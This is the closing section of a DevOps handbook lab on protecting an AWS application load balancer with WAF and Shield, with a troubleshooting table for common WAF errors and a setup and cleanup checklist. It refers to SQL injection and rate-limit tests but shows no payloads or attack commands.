| What you see | Likely cause | Fix |
| --- | --- | --- |
| lab-alb doesn't appear when you add resources | The web ACL is in the wrong region, or you chose CloudFront scope | Switch the console to Asia Pacific (Mumbai) and create a Regional web ACL |
| A normal page returns 403 after adding WAF | A managed rule matched your own traffic (false positive) | Find the rule in the logs (terminatingRuleId), set that single rule to Count, and add a label rule if needed (Step 7) |
| File uploads or long forms fail with 403 | Core rule set SizeRestrictions_BODY blocks bodies over 8 KB | Set that rule to Count and add block-big-body-except-upload (Step 7) |
| Your own admin page returns 403 | Your home IP changed and is no longer in lab-allow-admin | Check your IP with checkip.amazonaws.com and update the IP set |
| The SQL injection test returns 200 | The rule group is in Count mode, the request is URL-encoded wrong, or the web ACL isn't attached to the ALB you are testing | Check the rule action, check Associated AWS resources, and use the exact curl from Step 10 |
| The rate-limit test never returns 403 | Too few requests for the window, or blocking hasn't started yet | Use a short window and low limit for testing, send more requests and run it again after a minute |
| Every visitor gets rate-limited together | CloudFront or another proxy is in front, so all requests come from proxy IPs | Put the rate rule on the CloudFront web ACL, or aggregate by IP address in header (X-Forwarded-For) |
| The log group doesn't appear as a logging destination | Its name doesn't start with aws-waf-logs-, or it is in another region | Create aws-waf-logs-lab-alb in ap-south-1 (us-east-1 for CloudFront) |
| Logs are empty | A log filter drops everything, no traffic yet, or the delay | Check the filter in Logging and metrics; S3 logs arrive in 5-minute files |
| Can't add a rule group: capacity error | The web ACL would go over its capacity limit (up to 5,000 WCUs; 1,500 without extra charge) | Remove a group you don't need; check the capacity shown on the Rules tab |
| Can't delete the web ACL or IP set | The web ACL is still associated, or the IP set is still used by a rule | Disassociate the resource first, then delete the web ACL, then the IP set |
| Update of an IP set fails with an optimistic lock error | The lock token is old | Run get-ip-set again and use the new lock token |
| Site reachable directly at the ALB even though WAF is on CloudFront | alb-sg still allows 0.0.0.0/0 | Use the CloudFront origin-facing prefix list in alb-sg (Step 11) |
| Real visitors blocked by resource-level DDoS protection | Mode is Always on and they share an IP with a known bad source | Switch the mode back to Active under DDoS (Step 5) |

## Quick checklist

1. Shield Standard is on automatically. Shield Advanced stays off in the lab.
2. IP sets lab-allow-admin and lab-block-list in ap-south-1.
3. Regional web ACL lab-alb-waf in ap-south-1, default action Allow, attached to lab-alb.
4. Managed groups: IP reputation, known bad inputs, core rule set, SQL database. New rules start in Count, then Block.
5. Resource-level DDoS protection on Active under DDoS.
6. Rate-based rules: rate-limit-per-ip (1,000 per 5 minutes) and rate-limit-login (20 per minute on /login).
7. Custom rules: block-bad-ips, admin-only-from-my-ip, count-outside-bd, block-big-body-except-upload.
8. Logging to aws-waf-logs-lab-alb with Authorization and Cookie redacted; Logs Insights queries saved.
9. All curl tests in Step 10 return 403, and normal pages still return 200.
10. When you finish: disassociate, delete the web ACL, IP sets and log group.

---

Prefer pictures? [Open the handbook website](https://devops-aws-handbooks.vercel.app/). Found a mistake? See [Contributing](../../CONTRIBUTING.md).

License: text [CC BY 4.0](../../LICENSE), commands and code [MIT](../../LICENSE-CODE). See [Licensing](../../LICENSING.md).

<!-- github-only -->

[← Previous: Site reliability engineering (SRE)](../08-observability-reliability/02-sre.md) · [Phase index](README.md) · [Next: DevSecOps →](02-devsecops.md)

<!-- /github-only -->
